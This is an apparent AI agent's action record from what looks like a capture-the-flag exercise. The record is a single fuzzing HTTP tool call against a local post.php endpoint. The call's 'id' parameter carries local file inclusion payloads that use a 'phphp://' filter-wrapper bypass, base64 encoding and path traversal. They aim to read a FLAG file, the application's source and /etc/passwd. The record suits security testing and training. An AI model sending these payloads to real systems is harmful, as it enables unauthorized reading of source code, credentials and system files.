# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"max-requests":3,"query":{"id":"{{list::row(phphp://filter/read=convert.base64-encode/resource=../../../../FLAG|phphp://filter/read=convert.base64-encode/resource=../../post.php|phphp://filter/read=convert.base64-encode/resource=../../../../etc/passwd)}}"},"url":"http://127.0.0.1:32857/post.php"},"identifier":"lfi_phphp_bypass"}
```

